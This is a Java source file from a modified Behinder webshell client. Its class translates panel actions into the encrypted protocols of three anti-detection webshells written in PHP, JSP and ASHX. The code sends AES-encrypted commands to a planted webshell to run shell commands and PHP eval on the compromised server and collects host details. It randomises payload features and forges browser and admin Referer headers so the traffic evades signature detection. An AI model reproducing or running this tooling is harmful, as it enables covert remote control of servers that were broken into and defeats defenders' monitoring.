package net.rebeyond.behinder.core;

import java.io.ByteArrayOutputStream;
import java.net.URLEncoder;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;
import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import net.rebeyond.behinder.utils.Utils;
import org.json.JSONObject;

/**
 * 通用免杀壳翻译层：把冰蝎官方面板调用翻译成通杀壳线上协议。
 *
 * 开关：站点自定义请求头 X-Universal: php|jsp|ashx（探测后从实际发送头中剥离，不会发到线上）。
 * 密码须填 rebeyond（壳端 AES key = md5("rebeyond") 前 16 字节）。
 *
 * 三种壳的线上协议（与配套客户端 kaba2_php/c6e_send/d_send 一致）：
 *   php : POST body = d=urlencode(b64(AES-CBC(zeroIV,PKCS7)("create_function|"+code)))
 *         响应 = hex(AES-CBC-Dec(zeroIV)(bhex(out)+"Z"+0x00填充)) → 四步恢复
 *   jsp : POST body = b64(AES-CBC(zeroIV,PKCS7)(cmd))，响应 = b64(AES-CBC(zeroIV,PKCS7)(out))
 *   ashx: POST body = AES-CBC(IV=key,PKCS7)(cmd) 原始字节，响应 = hex(...) → 四步恢复
 *
 * 支持面板：Cmd(命令执行)、BasicInfo(连接信息)、Echo(连接测试)、Eval(仅PHP代码执行)。
 * 其余面板返回 fail 提示（通杀壳为命令壳，无文件管理/数据库能力）。
 */
public class UniversalTranslator {

    private static final byte[] ZEROIV = new byte[16];

    // 注意：PHP 壳端 explode('|') 取第一段，code 内不能出现 '|' 字符——一律 b64 包装或改用 ',' 分隔
    private static final String PHP_BASICINFO =
        "$d='';foreach(range('A','Z') as $c){if(@is_dir($c.':\\\\'))$d.=$c.',';}"
        + "echo PHP_OS.','.@getcwd().','.php_uname('m').','.$d;";

    public static String mode(Map<String, String> headers) {
        if (headers == null) {
            return null;
        }
        String m = headers.get("X-Universal");
        if (m == null) {
            return null;
        }
        m = m.trim().toLowerCase();
        return (m.equals("php") || m.equals("jsp") || m.equals("ashx")) ? m : null;
    }

    /* ============ ShellService 挂钩入口 ============ */

    /** parseCommonAction 替身：Cmd/BasicInfo 分发 */
    public static JSONObject dispatch(String url, String mode, String payloadName, Map<String, String> params,
            String keyHex, Map<String, String> headers) throws Exception {
        try {
            if (payloadName.equals("Cmd")) {
                return runCmd(url, mode, params.get("cmd"), keyHex, headers);
            }
            if (payloadName.equals("BasicInfo")) {
                return basicInfo(url, mode, keyHex, headers);
            }
            return fail("通用免杀壳仅支持：命令执行(Cmd)");
        } catch (Exception e) {
            return fail("翻译层执行失败: " + e.getMessage());
        }
    }

    /** echo 替身：连接测试，msg 必须与 content 一致 */
    public static JSONObject doEcho(String url, String mode, String content, String keyHex, Map<String, String> headers) throws Exception {
        String out;
        if (mode.equals("php")) {
            out = runPhp(url, "echo base64_decode('" + b64(content) + "');", keyHex, headers);
        } else {
            // JSP/ashx 壳端已是 cmd /c 整串执行，直接发 echo（嵌套 cmd /c 会引号错乱）
            out = runCmdLine(url, mode, "echo " + content, keyHex, headers);
        }
        out = out == null ? "" : out.replace("\r", "").replace("\n", "");
        JSONObject result = new JSONObject();
        result.put("status", "success");
        result.put("msg", out);
        return result;
    }

    /** eval 替身：仅 PHP 支持代码执行（b64 包装规避壳端 '|' 分割） */
    public static String doEval(String url, String mode, String sourceCode, String keyHex, Map<String, String> headers) throws Exception {
        if (!mode.equals("php")) {
            throw new Exception("通用免杀壳(JSP/ASHX)不支持代码执行，仅支持命令执行");
        }
        return runPhp(url, "eval(base64_decode('" + b64(sourceCode) + "'));", keyHex, headers);
    }

    /* ============ 面板翻译 ============ */

    private static JSONObject runCmd(String url, String mode, String cmd, String keyHex, Map<String, String> headers) throws Exception {
        String out;
        if (mode.equals("php")) {
            out = runPhp(url, "$o=@shell_exec(base64_decode('" + b64(cmd) + "'). ' 2>&1');echo $o;", keyHex, headers);
        } else {
            out = runCmdLine(url, mode, cmd, keyHex, headers);
        }
        JSONObject result = new JSONObject();
        result.put("status", out == null ? "fail" : "success");
        result.put("msg", out == null ? "" : out);
        return result;
    }

    private static JSONObject basicInfo(String url, String mode, String keyHex, Map<String, String> headers) throws Exception {
        String osInfo, currentPath, arch, driveList;
        if (mode.equals("php")) {
            String out = runPhp(url, PHP_BASICINFO, keyHex, headers);
            String[] parts = out == null ? new String[0] : out.replace("\r", "").replace("\n", "").split(",", -1);
            osInfo = parts.length > 0 ? parts[0] : "WINNT";
            currentPath = parts.length > 1 ? parts[1] : "C:/";
            arch = parts.length > 2 ? parts[2] : "x86";
            StringBuilder dl = new StringBuilder();
            for (int i = 3; i < parts.length; i++) {
                if (!parts[i].isEmpty()) dl.append(parts[i]).append(":,");
            }
            driveList = dl.length() > 0 ? dl.substring(0, dl.length() - 1) : "";
        } else {
            String out = runCmdLine(url, mode, "echo %PROCESSOR_ARCHITECTURE%;%CD%", keyHex, headers);
            String[] parts = out == null ? new String[0] : out.replace("\r", "").replace("\n", "").split(";", -1);
            arch = parts.length > 0 ? parts[0] : "AMD64";
            currentPath = parts.length > 1 ? parts[1] : "C:/";
            osInfo = "WINNT";
            driveList = "";
        }
        JSONObject inner = new JSONObject();
        inner.put("basicInfo", b64("<pre style='color:#0f0'>UniversalShell connected</pre>"));
        inner.put("driveList", b64(driveList.replace(":\\", ":/")));
        inner.put("currentPath", b64(currentPath.replace("\\", "/")));
        inner.put("osInfo", b64(osInfo));
        inner.put("arch", b64(arch));
        inner.put("localIp", b64(""));
        JSONObject result = new JSONObject();
        result.put("status", "success");
        result.put("msg", inner.toString());
        return result;
    }

    /* ============ 三协议收发 ============ */

    /** PHP 壳：form 字段 d + create_function 线上协议，四步恢复响应 */
    private static String runPhp(String url, String phpCode, String keyHex, Map<String, String> headers) throws Exception {
        byte[] key = keyBytes(keyHex);
        byte[] pt = (randomFunctionName() + "|/*" + randomCommentTag() + "*/" + phpCode).getBytes("UTF-8");
        byte[] enc = cbcEnc(key, ZEROIV, pt, true);
        String body = "d=" + URLEncoder.encode(b64(enc), "UTF-8");
        Map<String, String> h = cloneHeaders(url, headers);
        h.put("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
        byte[] resp = post(url, h, body.getBytes("UTF-8"));
        return recoverPd7r(resp, key);
    }

    /** JSP 壳：raw b64(AES(cmd))，响应 b64(AES(out)) 直接解 */
    private static String runJsp(String url, String cmd, String keyHex, Map<String, String> headers) throws Exception {
        byte[] key = keyBytes(keyHex);
        byte[] body = Base64.getEncoder().encode(cbcEnc(key, ZEROIV, cmd.getBytes("UTF-8"), true));
        Map<String, String> h = cloneHeaders(url, headers);
        h.put("Content-Type", "application/x-www-form-urlencoded");
        byte[] resp = post(url, h, body);
        byte[] raw = Base64.getDecoder().decode(new String(resp, "UTF-8").trim());
        Cipher c = Cipher.getInstance("AES/CBC/PKCS5Padding");
        c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new IvParameterSpec(ZEROIV));
        return new String(c.doFinal(raw), "UTF-8");
    }

    /** ashx 壳：raw AES(IV=key)(cmd)，四步恢复响应 */
    private static String runAshx(String url, String cmd, String keyHex, Map<String, String> headers) throws Exception {
        byte[] key = keyBytes(keyHex);
        byte[] body = cbcEnc(key, key, cmd.getBytes("UTF-8"), true);
        Map<String, String> h = cloneHeaders(url, headers);
        h.put("Content-Type", "application/octet-stream");
        byte[] resp = post(url, h, body);
        return recoverPd7r(resp, key);
    }

    private static String runCmdLine(String url, String mode, String cmd, String keyHex, Map<String, String> headers) throws Exception {
        if (mode.equals("jsp")) {
            return runJsp(url, cmd, keyHex, headers);
        }
        return runAshx(url, cmd, keyHex, headers);
    }

    /* ============ 四步响应恢复（PHP/ashx 的 pd7r 形态） ============ */

    private static String recoverPd7r(byte[] resp, byte[] key) throws Exception {
        String text = new String(resp, "UTF-8").trim();
        // 自适应：v5 纯 hex / v6 JSON(data) / v7 JSON(ver:2, data=盐+长度头+hex)
        String hexPart = text;
        boolean isV2 = false;
        if (text.startsWith("{")) {
            java.util.regex.Matcher dm = java.util.regex.Pattern
                    .compile("\"data\"\\s*:\\s*\"([0-9a-fA-F]+)\"").matcher(text);
            if (!dm.find()) {
                throw new Exception("JSON 响应中无 data 字段: " + text.substring(0, Math.min(80, text.length())));
            }
            hexPart = dm.group(1);
            isV2 = text.matches("(?s).*\"ver\"\\s*:\\s*2.*");
        }
        // ① hex 解码响应 → Y（壳端 CBC-Dec 输出，16 倍数）
        byte[] y = hexDecode(hexPart);
        if (y.length == 0 || y.length % 16 != 0) {
            throw new Exception("响应非密文形态(len=" + y.length + ")，壳可能未部署或版本不匹配");
        }
        // ② CBC-Enc(zeroIV, NoPadding) → 还原壳端明文 t
        byte[] x = cbcEnc(key, ZEROIV, y, false);
        String hx;
        if (isV2) {
            // v7：t = [8B 随机盐][4B 大端长度 N][hex(输出)][随机填充]
            if (x.length < 12) {
                throw new Exception("v7 响应过短(len=" + x.length + ")");
            }
            int len = ((x[8] & 0xFF) << 24) | ((x[9] & 0xFF) << 16) | ((x[10] & 0xFF) << 8) | (x[11] & 0xFF);
            if (len < 0 || len % 2 != 0 || 12 + len > x.length) {
                throw new Exception("v7 长度头非法(len=" + len + ", total=" + x.length + ")");
            }
            hx = new String(x, 12, len, "US-ASCII");
        } else {
            // v6 及以前：t 以 ASCII hex 开头，截取到第一个非 hex 字符（终止符）
            hx = new String(x, "US-ASCII").replaceAll("[^0-9a-fA-F].*$", "");
        }
        // ④ hex 解码 → 输出
        return new String(hexDecode(hx), "UTF-8");
    }

    /* ============ 基础工具 ============ */

    private static byte[] post(String url, Map<String, String> headers, byte[] body) throws Exception {
        Map<String, Object> r = Utils.sendPostRequestBinary(url, headers, body);
        return (byte[])r.get("data");
    }

    private static Map<String, String> cloneHeaders(String url, Map<String, String> headers) {
        Map<String, String> h = new HashMap<String, String>(headers);
        h.remove("X-Universal");
        h.remove("Content-Length");
        h.remove("Content-type");
        h.remove("Content-Type");
        // 浏览器拟真头组（来源：宿主 Edge 157 实测捕获，work/traffic/browser_headers.php xhr 模式）
        h.put("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36 Edg/157.0.0.0");
        h.put("sec-ch-ua", "\"Not-A.Brand\";v=\"99\", \"Microsoft Edge\";v=\"157\", \"Chromium\";v=\"157\"");
        h.put("sec-ch-ua-platform", "\"Windows\"");
        h.put("sec-ch-ua-mobile", "?0");
        h.put("Accept", "*/*");
        h.put("Sec-Fetch-Site", "same-origin");
        h.put("Sec-Fetch-Mode", "cors");
        h.put("Sec-Fetch-Dest", "empty");
        h.put("Accept-Language", "zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6");
        try {
            java.net.URL u = new java.net.URL(url);
            String origin = u.getProtocol() + "://" + u.getHost()
                    + (u.getPort() > 0 && u.getPort() != 80 && u.getPort() != 443 ? ":" + u.getPort() : "");
            h.put("Origin", origin);
            h.put("Referer", origin + "/admin/index.php");
        } catch (Exception ignore) {
            // url 异常时保留 GUI 原有 Referer
        }
        return h;
    }

    private static byte[] keyBytes(String keyHex) {
        return keyHex.substring(0, 16).getBytes(java.nio.charset.StandardCharsets.US_ASCII);
    }

    /** 随机大小写 create_function（PHP 函数名不区分大小写；消灭固定首块特征） */
    private static String randomFunctionName() {
        String base = "create_function";
        java.util.Random r = new java.util.Random();
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < base.length(); i++) {
            char c = base.charAt(i);
            sb.append(r.nextBoolean() ? Character.toUpperCase(c) : c);
        }
        return sb.toString();
    }

    /** 随机小写注释标签（只含 [a-z0-9]，不含 |） */
    private static String randomCommentTag() {
        String al = "abcdefghijklmnopqrstuvwxyz0123456789";
        java.util.Random r = new java.util.Random();
        int n = 4 + r.nextInt(9);
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < n; i++) {
            sb.append(al.charAt(r.nextInt(al.length())));
        }
        return sb.toString();
    }

    private static byte[] cbcEnc(byte[] key, byte[] iv, byte[] data, boolean padding) throws Exception {
        Cipher c = Cipher.getInstance(padding ? "AES/CBC/PKCS5Padding" : "AES/CBC/NoPadding");
        c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(key, "AES"), new IvParameterSpec(iv));
        return c.doFinal(data);
    }

    private static byte[] hexDecode(String s) {
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        for (int i = 0; i + 1 < s.length(); i += 2) {
            String p = s.substring(i, i + 2);
            if (!p.matches("[0-9a-fA-F]{2}")) {
                break;
            }
            bo.write(Integer.parseInt(p, 16));
        }
        return bo.toByteArray();
    }

    private static String b64(byte[] d) {
        return Base64.getEncoder().encodeToString(d);
    }

    private static String b64(String s) {
        return b64(s.getBytes(java.nio.charset.StandardCharsets.UTF_8));
    }

    private static JSONObject fail(String msg) {
        JSONObject r = new JSONObject();
        r.put("status", "fail");
        r.put("msg", msg);
        return r;
    }
}
